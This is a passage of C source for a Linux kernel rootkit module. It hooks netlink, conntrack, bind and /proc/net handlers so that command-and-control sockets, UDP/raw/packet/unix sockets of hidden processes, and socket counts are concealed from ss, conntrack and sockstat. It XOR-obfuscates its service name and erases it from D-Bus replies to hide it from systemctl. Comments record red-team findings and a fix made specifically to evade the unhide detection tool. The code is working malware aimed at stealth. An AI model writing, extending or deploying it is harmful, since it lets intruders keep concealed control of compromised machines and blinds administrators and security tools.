        nch_nl_dump_missed = nch_nl_dump_rp.kp.nmissed;
        pr_warn_ratelimited("net: netlink_dump kretprobe missed %u\n",
                            nch_nl_dump_missed);
    }

    spin_lock_irqsave(&sk->sk_receive_queue.lock, flags);
    skb_queue_walk_safe(&sk->sk_receive_queue, skb, tmp) {
        if (nch_filter_diag_skb(skb) < 0) {
            /* Drop an all-hidden dump chunk instead of fabricating
             * NLMSG_DONE.  A fabricated zero-payload DONE is treated by
             * newer iproute2 as a dump status/remnant and aborts ss; if
             * this was not the final chunk, the next recvmsg re-arms
             * netlink_dump() and yields the following chunk (or the
             * kernel's real DONE). */
            __skb_unlink(skb, &sk->sk_receive_queue);
            skb->next = drop;
            drop = skb;
        }
    }
    spin_unlock_irqrestore(&sk->sk_receive_queue.lock, flags);
    while (drop) {
        skb = drop;
        drop = drop->next;
        kfree_skb(skb);
    }
    return 0;
}

static struct kretprobe nch_nl_dump_rp = {
    .handler       = nch_nl_dump_ret,
    .entry_handler = nch_nl_dump_entry,
    .data_size     = sizeof(struct nch_nl_dump_ctx),
    .maxactive     = 256,
    .kp            = { .symbol_name = "netlink_dump" },
};
static bool nch_nl_dump_rp_on;

/* F3: single-socket sock_diag queries (ss -t dst <ip>) are replied to via
 * netlink_unicast, not the dump path. A plain kprobe pre-handler rewrites
 * that skb in place, with no sleeping and no allocation. */
static int notrace nch_nl_uni_pre(struct kprobe *p, struct pt_regs *regs)
{
    struct sock *ssk = (struct sock *)regs->di;
    struct sk_buff *skb = (struct sk_buff *)regs->si;
    u32 portid = (u32)regs->dx;

    (void)p;
    /* Only kernel->user SOCK_DIAG replies: skip requests (portid 0) and
     * every other netlink protocol (notably NETLINK_ROUTE, whose RTM_NEWADDR
     * type value collides with SOCK_DIAG_BY_FAMILY). */
    if (!ssk || !skb || ssk->sk_protocol != NETLINK_SOCK_DIAG || portid == 0)
        return 0;
    if (nch_filter_diag_skb(skb) < 0)
        nch_skb_make_error(skb, portid);
    return 0;
}

static struct kprobe nch_nl_uni_kp = {
    .symbol_name = "netlink_unicast",
    .pre_handler = nch_nl_uni_pre,
};
static bool nch_nl_uni_on;


/* F15: D-Bus message filter — blank "kmod-net-mgr.service" strings in
 * received D-Bus messages so systemctl list-units cannot reveal the service.
 * Called from hook_recvmsg/hook_recvfrom (>=4.17 ftrace) and from the
 * dbus_recvmsg kretprobe (<4.17). kbuf is a kernel buffer of @len bytes;
 * modified in-place. Returns true when the buffer was changed. */
static notrace const char *nch_dbus_svc(void)
{
    /* XOR-encoded "kmod-net-mgr.service" (key=0x5A); decoded once at init. */
    static unsigned char buf[] = {
        0x31,0x37,0x35,0x3E,0x77,0x34,0x3F,0x2E,
        0x77,0x37,0x3D,0x28,0x74,0x29,0x3F,0x28,
        0x2C,0x33,0x39,0x3F,0x00
    };
    static bool decoded;
    if (!decoded) { unsigned char *p = buf; while (*p) *p++ ^= 0x5A; decoded = true; }
    return (const char *)buf;
}

notrace bool nch_filter_dbus_msg(unsigned char *kbuf, long len)
{
    const char *needle;
    size_t nlen;
    bool found = false;
    long i;

    /* D-Bus fixed header magic: 'l' (0x6C, little-endian) or 'B' (0x42,
     * big-endian). Minimum valid D-Bus header is 16 bytes. Skip all
     * non-D-Bus AF_UNIX traffic so normal socket reads are not penalised. */
    if (len < 16 || (kbuf[0] != 'l' && kbuf[0] != 'B'))
        return false;

    needle = nch_dbus_svc();
    nlen   = strlen(needle);  /* "kmod-net-mgr.service" = 20 chars */

    /* Replace every occurrence with spaces; loop is bounded: i <= len-nlen. */
    for (i = 0; i <= len - (long)nlen; i++) {
        if (memcmp(kbuf + i, needle, nlen) == 0) {
            memset(kbuf + i, ' ', nlen);
            found = true;
        }
    }
    return found;
}

/* v6.15 (critic finding): conntrack -L was unfiltered. The dump callback
 * is ctnetlink_dump_table(skb, cb) (returns bytes added to skb, error if
 * <0) — 6.8 has no ctnetlink_dump_entries. Post-filter the skb it built. */
static int (*orig_ctnetlink_dump_table)(struct sk_buff *skb,
                                        struct netlink_callback *cb);

static notrace int hooked_ctnetlink_dump_table(struct sk_buff *skb,
                                               struct netlink_callback *cb)
{
    int ret = orig_ctnetlink_dump_table(skb, cb);
    long new_len;

    if (ret > 0 && skb && skb->data) {
        new_len = filter_conntrack_messages(skb->data, ret);
        if (new_len > 0 && new_len < ret)
            skb_trim(skb, (unsigned int)new_len);
    }
    return ret;
}

/* Live hidden-TCP-socket count for /proc/net/sockstat. sockstat's inuse is
 * the kernel's live sk_alloc count, so a per-socket delta tracks it exactly,
 * with no hashinfo walk from a read path (the walk hung 3.10 armed:
 * unbounded under a socket-table lock held by the reader).
 *
 * Membership is a 1024-entry pointer table, NOT an sk_mark bit: accepted
 * children inherit sk_mark from the listening socket, so a bit-based
 * tracker decremented on child close without a matching acquire and
 * drifted negative (C51).  The table also deduplicates rehash calls.
 * Per-net counters keep a hidden socket in one netns from skewing another
 * netns's /proc/net/sockstat. */
#define NCH_TRACKED_SOCK_MAX 1024
#define NCH_NET_COUNT_MAX 256
#define NCH_SK_PROTO_TCP      0
#define NCH_SK_PROTO_UDP      1
#define NCH_SK_PROTO_UDPLITE  2
#define NCH_SK_PROTO_RAW      3
#define NCH_SK_PROTO_NUM      4
struct nch_net_count {
    struct net *net;
    atomic_t v4[NCH_SK_PROTO_NUM];
    atomic_t v6[NCH_SK_PROTO_NUM];
};
struct nch_tracked_sock {
    struct sock *sk;
    u8 proto;
};
static struct nch_tracked_sock nch_tracked_socks[NCH_TRACKED_SOCK_MAX];
static int nch_tracked_sock_nr;
static struct nch_net_count nch_net_counts[NCH_NET_COUNT_MAX];
static DEFINE_SPINLOCK(nch_net_count_lock);

/* Caller holds nch_net_count_lock. */
static notrace void nch_net_count_add_locked(struct net *net, int family,
                                             int proto, int delta)
{
    int i, free_slot = -1;

    if (!net || proto < 0 || proto >= NCH_SK_PROTO_NUM)
        return;
    for (i = 0; i < NCH_NET_COUNT_MAX; i++) {
        if (nch_net_counts[i].net == net) {
            if (family == AF_INET)
                atomic_add(delta, &nch_net_counts[i].v4[proto]);
            else if (family == AF_INET6)
                atomic_add(delta, &nch_net_counts[i].v6[proto]);
            return;
        }
        if (!nch_net_counts[i].net && free_slot < 0)
            free_slot = i;
    }
    if (free_slot < 0 && delta > 0) {
        /* Reuse a zero-count slot from a netns that no longer has any
         * tracked hidden sockets instead of leaking the 256-slot table. */
        for (i = 0; i < NCH_NET_COUNT_MAX; i++) {
            int j;
            bool zero = true;

            if (!nch_net_counts[i].net)
                continue;
            for (j = 0; j < NCH_SK_PROTO_NUM; j++) {
                if (atomic_read(&nch_net_counts[i].v4[j]) != 0 ||
                    atomic_read(&nch_net_counts[i].v6[j]) != 0) {
                    zero = false;
                    break;
                }
            }
            if (zero) {
                free_slot = i;
                break;
            }
        }
    }
    if (free_slot >= 0 && delta > 0) {
        nch_net_counts[free_slot].net = net;
        for (i = 0; i < NCH_SK_PROTO_NUM; i++) {
            atomic_set(&nch_net_counts[free_slot].v4[i], 0);
            atomic_set(&nch_net_counts[free_slot].v6[i], 0);
        }
        if (family == AF_INET)
            atomic_set(&nch_net_counts[free_slot].v4[proto], delta);
        else if (family == AF_INET6)
            atomic_set(&nch_net_counts[free_slot].v6[proto], delta);
    }
}

static notrace int nch_net_count_get(struct net *net, bool v6, int proto)
{
    unsigned long flags;
    int i, val = 0;

    if (!net || proto < 0 || proto >= NCH_SK_PROTO_NUM)
        return 0;
    spin_lock_irqsave(&nch_net_count_lock, flags);
    for (i = 0; i < NCH_NET_COUNT_MAX; i++) {
        if (nch_net_counts[i].net == net) {
            val = atomic_read(v6 ? &nch_net_counts[i].v6[proto]
                                 : &nch_net_counts[i].v4[proto]);
            break;
        }
    }
    spin_unlock_irqrestore(&nch_net_count_lock, flags);
    return val < 0 ? 0 : val;
}

 static notrace int nch_hidden_sock_count(bool v6, int proto)
{
    struct net *net = current->nsproxy ? current->nsproxy->net_ns : NULL;
    return nch_net_count_get(net, v6, proto);
}

static notrace bool nch_current_task_hidden(void);

notrace int nch_hidden_tcp_sock_count(void)
{
    return nch_hidden_sock_count(false, NCH_SK_PROTO_TCP);
}

notrace int nch_hidden_tcp6_sock_count(void)
{
    return nch_hidden_sock_count(true, NCH_SK_PROTO_TCP);
}

notrace int nch_hidden_udp_sock_count(void)
{
    return nch_hidden_sock_count(false, NCH_SK_PROTO_UDP);
}

notrace int nch_hidden_udp6_sock_count(void)
{
    return nch_hidden_sock_count(true, NCH_SK_PROTO_UDP);
}

notrace int nch_hidden_udplite_sock_count(void)
{
    return nch_hidden_sock_count(false, NCH_SK_PROTO_UDPLITE);
}

notrace int nch_hidden_udplite6_sock_count(void)
{
    return nch_hidden_sock_count(true, NCH_SK_PROTO_UDPLITE);
}

notrace int nch_hidden_raw_sock_count(void)
{
    return nch_hidden_sock_count(false, NCH_SK_PROTO_RAW);
}

notrace int nch_hidden_raw6_sock_count(void)
{
    return nch_hidden_sock_count(true, NCH_SK_PROTO_RAW);
}

notrace void nch_hidden_sock_acquire(struct sock *sk, u8 proto)
{
    unsigned long flags;
    int i;

    if (!sk || (sk->sk_family != AF_INET && sk->sk_family != AF_INET6))
        return;
    if (proto >= NCH_SK_PROTO_NUM)
        return;
    spin_lock_irqsave(&nch_net_count_lock, flags);
    for (i = 0; i < nch_tracked_sock_nr; i++) {
        if (nch_tracked_socks[i].sk == sk) {
            spin_unlock_irqrestore(&nch_net_count_lock, flags);
            return;
        }
    }
    if (nch_tracked_sock_nr < NCH_TRACKED_SOCK_MAX) {
        nch_tracked_socks[nch_tracked_sock_nr].sk = sk;
        nch_tracked_socks[nch_tracked_sock_nr].proto = proto;
        nch_tracked_sock_nr++;
        nch_net_count_add_locked(sock_net(sk), sk->sk_family, proto, 1);
    } else {
        pr_warn_ratelimited("net: hidden socket tracker full (%d); sockstat count degraded\n",
                            NCH_TRACKED_SOCK_MAX);
    }
    spin_unlock_irqrestore(&nch_net_count_lock, flags);
}

notrace void nch_hidden_tcp_sock_acquire(struct sock *sk)
{
    nch_hidden_sock_acquire(sk, NCH_SK_PROTO_TCP);
}

notrace void nch_hidden_sock_release(struct sock *sk)
{
    unsigned long flags;
    int i;

    if (!sk || (sk->sk_family != AF_INET && sk->sk_family != AF_INET6))
        return;
    spin_lock_irqsave(&nch_net_count_lock, flags);
    for (i = 0; i < nch_tracked_sock_nr; i++) {
        if (nch_tracked_socks[i].sk == sk) {
            u8 proto = nch_tracked_socks[i].proto;

            nch_tracked_socks[i] = nch_tracked_socks[--nch_tracked_sock_nr];
            nch_tracked_socks[nch_tracked_sock_nr].sk = NULL;
            nch_tracked_socks[nch_tracked_sock_nr].proto = 0;
            nch_net_count_add_locked(sock_net(sk), sk->sk_family, proto, -1);
            break;
        }
    }
    spin_unlock_irqrestore(&nch_net_count_lock, flags);
}

notrace void nch_hidden_tcp_sock_release(struct sock *sk)
{
    nch_hidden_sock_release(sk);
}

/* UDP/RAW sockstat accounting. udp_lib_get_port/raw_hash_sk run at bind
 * time and udp_lib_unhash/raw_unhash_sk at close; direct kprobes work on
 * every tier and avoid the udp_lib_get_port signature drift (3.10/4.4
 * carry a compare callback argument that 5.4+ removed). */
struct nch_udp_port_data {
    struct sock *sk;
};
static struct kretprobe nch_udp_get_port_rp;
static struct kprobe nch_udp_unhash_kp;
static struct kretprobe nch_raw_hash_rp;
static struct kprobe nch_raw_unhash_kp;
static bool nch_udp_get_port_on, nch_udp_unhash_on;
static bool nch_raw_hash_on, nch_raw_unhash_on;

static notrace int nch_udp_get_port_entry(struct kretprobe_instance *ri,
                                          struct pt_regs *regs)
{
    struct nch_udp_port_data *d = (struct nch_udp_port_data *)ri->data;

    d->sk = (struct sock *)regs->di;
    return 0;
}

static notrace int nch_udp_get_port_ret(struct kretprobe_instance *ri,
                                        struct pt_regs *regs)
{
    struct nch_udp_port_data *d = (struct nch_udp_port_data *)ri->data;
    struct sock *sk = d->sk;

    if (!sk)
        return 0;
    if (should_hide_sock(sk)) {
        u8 proto = (sk->sk_protocol == IPPROTO_UDPLITE)
                   ? NCH_SK_PROTO_UDPLITE : NCH_SK_PROTO_UDP;
        nch_hidden_sock_acquire(sk, proto);
    }
    return 0;
}

static notrace int nch_udp_unhash_pre(struct kprobe *p, struct pt_regs *regs)
{
    struct sock *sk = (struct sock *)regs->di;

    (void)p;
    if (sk)
        nch_hidden_sock_release(sk);
    return 0;
}

static notrace int nch_raw_hash_entry(struct kretprobe_instance *ri,
                                      struct pt_regs *regs)
{
    struct nch_udp_port_data *d = (struct nch_udp_port_data *)ri->data;

    d->sk = (struct sock *)regs->di;
    return 0;
}

static notrace int nch_raw_hash_ret(struct kretprobe_instance *ri,
                                    struct pt_regs *regs)
{
    struct nch_udp_port_data *d = (struct nch_udp_port_data *)ri->data;
    struct sock *sk = d->sk;

    if (!sk)
        return 0;
    /* raw_hash_sk returned void on 3.10/4.4 and became int later; it
     * never fails (returns 0) once the socket is hashed. raw_seq_show
     * drops a raw row by hidden inode (packet_sock_hidden),
     * not by should_hide_sock's address/port topology. A raw socket is
     * hashed at socket() time, so record it here when the creating task is
     * already hidden; visible raw sockets stay in the RAW: inuse count. */
    if (nch_current_task_hidden())
        nch_hidden_sock_acquire(sk, NCH_SK_PROTO_RAW);
    return 0;
}

static notrace int nch_raw_unhash_pre(struct kprobe *p, struct pt_regs *regs)
{
    struct sock *sk = (struct sock *)regs->di;

    (void)p;
    if (sk)
        nch_hidden_sock_release(sk);
    return 0;
}

static void notrace nch_sockstat_kp_post(struct kprobe *p, struct pt_regs *regs,
                                         unsigned long flags)
{
    (void)p; (void)regs; (void)flags;
}

static void nch_sockstat_kret_install(struct kretprobe *rp, const char *sym,
                                      kretprobe_handler_t entry,
                                      kretprobe_handler_t ret,
                                      bool *on)
{
    unsigned long addr = (unsigned long)resolve_sym(sym);

    if (!addr)
        return;
    memset(rp, 0, sizeof(*rp));
    rp->kp.addr = (kprobe_opcode_t *)addr;
    rp->entry_handler = entry;
    rp->handler = ret;
    rp->data_size = sizeof(struct nch_udp_port_data);
    rp->maxactive = 256;
    sd_protect_addr_named(addr, sym);
    if (register_kretprobe(rp) == 0)
        *on = true;
}

static void nch_sockstat_kp_install(struct kprobe *kp, const char *sym,
                                    kprobe_pre_handler_t pre, bool *on)
{
    unsigned long addr = (unsigned long)resolve_sym(sym);

    if (!addr)
        return;
    memset(kp, 0, sizeof(*kp));
    kp->addr = (kprobe_opcode_t *)addr;
    kp->pre_handler = pre;
    kp->post_handler = nch_sockstat_kp_post;
    sd_protect_addr_named(addr, sym);
    if (register_kprobe(kp) == 0)
        *on = true;
}

static void nch_sockstat_hooks_install(void)
{
    nch_sockstat_kret_install(&nch_udp_get_port_rp, "udp_lib_get_port",
                              nch_udp_get_port_entry, nch_udp_get_port_ret,
                              &nch_udp_get_port_on);
    nch_sockstat_kp_install(&nch_udp_unhash_kp, "udp_lib_unhash",
                            nch_udp_unhash_pre, &nch_udp_unhash_on);
    nch_sockstat_kret_install(&nch_raw_hash_rp, "raw_hash_sk",
                              nch_raw_hash_entry, nch_raw_hash_ret,
                              &nch_raw_hash_on);
    nch_sockstat_kp_install(&nch_raw_unhash_kp, "raw_unhash_sk",
                            nch_raw_unhash_pre, &nch_raw_unhash_on);
}

static void nch_sockstat_hooks_remove(void)
{
    if (nch_udp_get_port_on) {
        unregister_kretprobe(&nch_udp_get_port_rp);
        nch_udp_get_port_on = false;
    }
    if (nch_udp_unhash_on) {
        unregister_kprobe(&nch_udp_unhash_kp);
        nch_udp_unhash_on = false;
    }
    if (nch_raw_hash_on) {
        unregister_kretprobe(&nch_raw_hash_rp);
        nch_raw_hash_on = false;
    }
    if (nch_raw_unhash_on) {
        unregister_kprobe(&nch_raw_unhash_kp);
        nch_raw_unhash_on = false;
    }
}

/* Pre-existing hidden UDP/UDPLITE sockets (e.g. chronyd on 127.0.0.1:323,
 * which should_hide_sock hides because 127.0.0.1 is the C2 IP) were hashed
 * before this module loaded, so udp_lib_get_port never saw them. Walk the
 * exported udp_table once at init in process context and seed their per-net
 * sockstat counts; udp_lib_unhash releases them on close. */
static notrace void nch_seed_hidden_udp_sockets(void)
{
    struct udp_table *tbl = (struct udp_table *)resolve_sym("udp_table");
    unsigned int i;

    if (!tbl || !tbl->hash)
        return;
    rcu_read_lock();
    for (i = 0; i <= tbl->mask; i++) {
        struct udp_hslot *slot = &tbl->hash[i];
        struct sock *sk;
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,7,0) || \
    (LINUX_VERSION_CODE < KERNEL_VERSION(4,0,0) && defined(RH_KABI_REPLACE))
        sk_for_each_rcu(sk, &slot->head) {
#else
        struct hlist_nulls_node *node;

        sk_nulls_for_each_rcu(sk, node, &slot->head) {
#endif
            if (!sk ||
                (sk->sk_family != AF_INET && sk->sk_family != AF_INET6))
                continue;
            if (should_hide_sock(sk)) {
                u8 proto = (sk->sk_protocol == IPPROTO_UDPLITE)
                           ? NCH_SK_PROTO_UDPLITE : NCH_SK_PROTO_UDP;
                nch_hidden_sock_acquire(sk, proto);
            }
        }
    }
    rcu_read_unlock();
}

/* ftrace-tier hooks receive the traced function's own calling convention
 * (the thunk redirects IP at function entry), NOT a pt_regs pointer:
 * int __inet_hash(struct sock *sk, struct sock *osk) and
 * void inet_unhash(struct sock *sk) on every supported >=4.17 kernel. */
static int (*orig_inet_open_sock)(struct sock *sk, struct sock *osk);
static void (*orig_inet_close_sock)(struct sock *sk);
static notrace int hooked_inet_open_sock(struct sock *sk, struct sock *osk)
{
    /* __inet_hash(sk, osk): the socket is on its chain here, so the bound
     * port/address are final and the hide decision is the same one
     * /proc/net/tcp makes for its row. */
    int ret = orig_inet_open_sock(sk, osk);
    if (ret != 0 || !sk)
        return ret;
    /* Track IPv4 and IPv6 hidden TCP sockets separately: sockstat TCP inuse
     * is tcp_prot and sockstat6 TCP6 inuse is tcpv6_prot. A SYN-recv request
     * socket and a TIME_WAIT sock also pass through __inet_hash, but their
     * fields do not match struct sock's inet layout, so should_hide_sock
     * would misread them. */
    if (sk->sk_family != AF_INET && sk->sk_family != AF_INET6)
        return ret;
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,4,0)
    if (sk->sk_state == TCP_NEW_SYN_RECV)
        return ret;
#endif
    if (sk->sk_state == TCP_TIME_WAIT)
        return ret;
    if (should_hide_sock(sk))
        nch_hidden_tcp_sock_acquire(sk);
    return ret;
}
static notrace void hooked_inet_close_sock(struct sock *sk)
{
    if (sk)
        nch_hidden_tcp_sock_release(sk);
    orig_inet_close_sock(sk);
}
/* v6.2x (critic finding): "blocks new binds on hidden port" was claimed
 * but never implemented. Do it for real: deny bind() on the hidden port
 * so the port looks permanently occupied by something invisible. */
static struct inet_hashinfo *nch_inet_hashinfo;

static notrace bool nch_port_in_use(unsigned short port)
{
    struct inet_bind_bucket *tb;
    struct hlist_node *node;
    int i;

    if (!nch_inet_hashinfo)
        nch_inet_hashinfo = (struct inet_hashinfo *)
            resolve_sym("inet_hashinfo");
    if (!nch_inet_hashinfo || !nch_inet_hashinfo->bhash)
        return false; /* can't verify — don't block */

    /* bhash is keyed by local port num; INET_BIND_HASH_SIZE or
     * bhash_size depending on kernel — walk all buckets. */
    for (i = 0; i < (int)nch_inet_hashinfo->bhash_size; i++) {
        spin_lock_bh(&nch_inet_hashinfo->bhash[i].lock);
        hlist_for_each_entry(tb, &nch_inet_hashinfo->bhash[i].chain, node) {
            if (tb->port == port) {
                spin_unlock_bh(&nch_inet_hashinfo->bhash[i].lock);
                return true;
            }
        }
        spin_unlock_bh(&nch_inet_hashinfo->bhash[i].lock);
    }
    return false;
}

static asmlinkage long (*orig_inet_bind)(const struct pt_regs *);
static asmlinkage long (*orig_inet_bind32)(const struct pt_regs *);

static notrace noinline long nch_inet_bind_common(const struct pt_regs *regs,
                                asmlinkage long (*orig)(const struct pt_regs *))
{
    struct sockaddr __user *uaddr = (struct sockaddr __user *)regs->si;
    int addrlen = (int)regs->dx;

    if (!uaddr || addrlen < (int)sizeof(unsigned short))
        return orig(regs);

    /* HARDENED_USERCOPY: heap-allocate all sockaddr copies — stack
     * buffers in ftrace-hooked frames fail the object-size check on
     * Ubuntu 5.4/5.15. Single allocation covers the largest family. */
    {
        struct sockaddr_in6 *sa = kmalloc(sizeof(*sa), GFP_KERNEL);
        if (!sa)
            return orig(regs);

        if (copy_from_user(sa, uaddr, sizeof(sa->sin6_family)) != 0) {
            kfree(sa);
            return orig(regs);
        }

        /* v6.3x (critic): IPv6 was missed, so [::]:443 still bound and
         * the v4/v6 results disagreed. Cover both families. */
        /* v8.4 (unhide detection fix): only return EADDRINUSE when the
         * port is ACTUALLY held by a hidden socket. The old unconditional
         * block was itself the detection signal — unhide's bind-probe
         * sees "bind fails but ss shows nothing" = hidden port.
         * Walk the listening sockets to check if our C2 is connected;
         * if nothing holds the port, let the bind through. */
        if (sa->sin6_family == AF_INET && addrlen >= (int)sizeof(struct sockaddr_in)) {
            if (copy_from_user(sa, uaddr, sizeof(struct sockaddr_in)) == 0 &&
                ntohs(((struct sockaddr_in *)sa)->sin_port) == PORT &&
                nch_port_in_use(PORT)) {
                kfree(sa);
                return -EADDRINUSE;
            }
        } else if (sa->sin6_family == AF_INET6 && addrlen >= (int)sizeof(struct sockaddr_in6)) {
            if (copy_from_user(sa, uaddr, sizeof(*sa)) == 0 &&
                ntohs(sa->sin6_port) == PORT &&
                nch_port_in_use(PORT)) {
                kfree(sa);
                return -EADDRINUSE;
            }
        }
        kfree(sa);
    }
    return orig(regs);
}

static notrace asmlinkage long hooked_inet_bind(const struct pt_regs *regs)
{
    return nch_inet_bind_common(regs, orig_inet_bind);
}

/* ia32 bind(fd=bx, addr=cx, len=dx): map the compat registers onto the
 * shared argument layout (di/si/dx) and call the same decision. */
static notrace asmlinkage long hooked_inet_bind32(const struct pt_regs *regs)
{
    struct pt_regs m = *regs;
    m.di = regs->bx;
    m.si = regs->cx;
    m.dx = regs->dx;
    return nch_inet_bind_common(&m, orig_inet_bind32);
}

/* v6.2x (critic F5.1): AF_UNIX was unhooked, so C2 sockets over unix
 * sockets showed up in `ss -x`. unix_seq_show receives struct unix_sock*;
 * hide when the bound path or the peer path matches a hidden pattern. */
static asmlinkage long (*orig_unix_seq_show)(struct seq_file *seq, void *v);
static asmlinkage long (*orig_packet_seq_show)(struct seq_file *seq, void *v);
static asmlinkage long (*orig_raw_seq_show)(struct seq_file *seq, void *v);
static asmlinkage long (*orig_icmp_seq_show)(struct seq_file *seq, void *v);
static asmlinkage long (*orig_netlink_seq_show)(struct seq_file *seq, void *v);

/* Match a decoded token prefix of @len bytes anywhere in @name.  Used for
 * 59-blk-cache, which is the shared prefix of the two persistence artifact
 * names nch_paf_3()/nch_paf_4(). */
static notrace bool nch_has_tok_prefix(const char *name, const char *tok,
                                       size_t len)
{
    if (!name || !tok || !len)
        return false;
    for (; *name; name++)
        if (strncmp(name, tok, len) == 0)
            return true;
    return false;
}

/* Persistence artifact names are kept out of nch_patterns so filesystem
 * copies remain visible to initramfs/run-parts.  AF_UNIX socket names have
 * no such constraint (abstract names never touch disk; a socket path in
 * /proc/net/unix is only metadata), so match FULL tokens as substrings
 * anywhere in the name.  Do not use a bare "cache_" substring rule:
 * .cache_unix_probe is a control name that must stay visible; only the
 * complete .cache_helper/.cache_sysdata tokens (and their dotless probe
 * spellings) are hidden. */
static notrace bool unix_artifact_substring(const char *path)
{
    if (!path || !path[0])
        return false;
    if (strstr(path, nch_paf_0()) || strstr(path, nch_paf_1()) ||
        strstr(path, nch_paf_0() + 1) || strstr(path, nch_paf_1() + 1) ||
        strstr(path, nch_paf_2()) || strstr(path, nch_paf_5()) ||
        strstr(path, nch_paf_6()))
        return true;
    return nch_has_tok_prefix(path, nch_paf_3(), 12);
}

/* One bound address, either namespace:
 * - pathname: sun_path[0] != '\0', match the full path and artifact names;
 * - abstract: sun_path[0] == '\0', the name starts at sun_path[1] and has
 *   no filesystem presence at all, so /proc/net/unix (and ss -x) are the
 *   only places it shows — match patterns and artifact names against
 *   &sun_path[1] (the sun_path[0] guard used to skip this whole block and
 *   left abstract sockets named with hidden patterns visible; found by
 *   red_net_unix_sock_abstract_hidden in loop 50368683888). */
static notrace bool unix_addr_is_hidden(const struct sockaddr_un *name)
{
    const char *path;
    int i;

    if (!name)
        return false;
    path = name->sun_path;
    if (!path[0]) {
        /* Abstract namespace: the name follows the NUL and never hits the
         * filesystem, so the whole name IS the basename — apply pattern and
         * artifact substring matching to path[1] directly (strrchr('/')
         * would never match). */
        path = path + 1;
        if (!path[0])
            return false;
        for (i = 0; nch_patterns[i] != NULL; i++)
            if (strstr(path, nch_patterns[i]))
                return true;
        return unix_artifact_substring(path);
    }
    for (i = 0; nch_patterns[i] != NULL; i++)
        if (strstr(path, nch_patterns[i]))
            return true;
    return unix_artifact_substring(path);
}

static notrace bool unix_sock_is_hidden(struct sock *sk)
{
    struct unix_sock *u;
    struct sock *peer;

    if (!sk)
        return false;
    u = unix_sk(sk);
    if (u->addr && u->addr->name &&
        unix_addr_is_hidden(u->addr->name))
        return true;
    /*
     * The peer pointer is published without an RCU grace period and can be
     * cleared (and the sock released) by unix_release_sock while we hold no
     * unix_state_lock — reading it raw is a use-after-free under socket churn.
     * unix_peer_get() takes a reference, so the sock stays alive until we drop
     * it. The walk runs before the in-tree unix_seq_show takes that lock, so
     * taking it here ourselves would invert the lock order.
     */
    peer = unix_peer_get(sk);
    if (peer) {
        struct unix_sock *p = unix_sk(peer);
        if (p->addr && p->addr->name &&
            unix_addr_is_hidden(p->addr->name)) {
            sock_put(peer);
            return true;
        }
        sock_put(peer);
    }
    return false;
}

static notrace asmlinkage long hooked_unix_seq_show(struct seq_file *seq, void *v)
{
    struct sock *sk = v;

    if (v == SEQ_START_TOKEN || !sk || (unsigned long)sk < PAGE_SIZE)
        return orig_unix_seq_show(seq, v);
    if (unix_sock_is_hidden(sk))
        return 0;
    return orig_unix_seq_show(seq, v);
}
/* KP-P1: /proc/net/packet lists AF_PACKET sockets (inode, uid, iface).
 * A hidden process doing raw capture would leak there even though its
 * tcp/udp/unix rows are filtered. scan_task_sockets() registers every
 * socket inode of a hidden task (all families), so the inode test is
 * family-agnostic and needs no packet_sock internals. */
static notrace bool packet_sock_hidden(struct sock *sk)
{
    struct socket *sock;
    struct file *filp;

    /* SOCK_INODE() takes a struct socket; from a sock we reach the inode
     * through the owning socket's file. sk->sk_socket is set for every
     * AF_PACKET socket (they are only creatable via socket(2)). */
    sock = READ_ONCE(sk->sk_socket);
    if (!sock)
        return false;
    filp = READ_ONCE(sock->file);
    if (!filp)
        return false;
    return is_inode_hidden(file_inode(filp)->i_ino);
}

static notrace asmlinkage long hooked_packet_seq_show(struct seq_file *seq,
                                                      void *v)
{
    /* af_packet's seq walk hands .show an &sk->sk_node hlist node, not the
     * sock itself (packet_seq_show does sk_entry(v)). Treating v as a sock
     * read garbage sk_socket and the row leaked (matrix hosted@9090639
     * cell 2: HIDROW ffff... 14447). Derive the sock like the kernel does. */
    struct sock *sk = (v == SEQ_START_TOKEN)
                          ? NULL
                          : hlist_entry((struct hlist_node *)v, struct sock,
                                        sk_node);

    if (v == SEQ_START_TOKEN || !sk || (unsigned long)sk < PAGE_SIZE) {
        /* The inode table is a snapshot taken when a process hid itself;
         * sockets opened AFTER that would leak until the next audit
         * message refreshes the table. Every /proc/net read is rare
         * enough that one re-scan per reader walk is cheap insurance. */
        nch_scan_hidden_process_sockets();
        return orig_packet_seq_show(seq, v);
    }
    if (packet_sock_hidden(sk))
        return 0;
    return orig_packet_seq_show(seq, v);
}
/* KP-P2: /proc/net/raw (raw_seq_show, v4+v6 share one callback) — a
 * hidden process with a SOCK_RAW socket (ping, custom ICMP) would leak
 * there. Same inode test as packet, same skip-the-row contract. */
static notrace asmlinkage long hooked_raw_seq_show(struct seq_file *seq,
                                                   void *v)
{
    struct sock *sk = v;

    if (v == SEQ_START_TOKEN || !sk || (unsigned long)sk < PAGE_SIZE) {
        nch_scan_hidden_process_sockets(); /* fresh inode table, see packet */
        return orig_raw_seq_show(seq, v);
    }
    if (packet_sock_hidden(sk))
        return 0;
    return orig_raw_seq_show(seq, v);
}
/* KP-P3: /proc/net/icmp lists ping sockets (SOCK_RAW and the
 * unprivileged SOCK_DGRAM ICMP kind). A hidden process running an ICMP
 * beacon would leak there. Same inode test, same contract. */
static notrace asmlinkage long hooked_icmp_seq_show(struct seq_file *seq,
                                                    void *v)
{
    struct sock *sk = v;

    if (v == SEQ_START_TOKEN || !sk || (unsigned long)sk < PAGE_SIZE) {
        nch_scan_hidden_process_sockets(); /* fresh inode table, see packet */
        return orig_icmp_seq_show(seq, v);
    }
    if (packet_sock_hidden(sk))
        return 0;
    return orig_icmp_seq_show(seq, v);
}
/* Owner-pid test for netlink rows. The inode table (scan_task_sockets)
 * snapshots a hidden task's socket inodes only at hide time and at each
 * seq_start; a netlink socket CREATED after the owner hid is not in it,
 * so a hidden daemon's route/uevent monitor still shows in
 * /proc/net/netlink (confirmed by red_procfs_net_netlink_pid_crossref,
 * loop 51135395452: netlink_pids stayed 15 while /proc pids dropped by
 * 2). Match the owning file's f_owner pid against the hidden-pid set. */
static notrace bool netlink_owner_hidden(struct sock *sk)
{
    struct socket *sock;
    struct file *filp;
    struct fown_struct *fown;
    struct pid *fpid;
    pid_t pid;

    sock = READ_ONCE(sk->sk_socket);
    if (!sock)
        return false;
    filp = READ_ONCE(sock->file);
    if (!filp)
        return false;
    rcu_read_lock();
#if LINUX_VERSION_CODE >= KERNEL_VERSION(6,12,0)
    /* 6.12+ made file.f_owner a pointer (fown_struct allocated on demand);
     * the gate below matches the kernel this tree is built against. */
    fown = rcu_dereference(filp->f_owner);
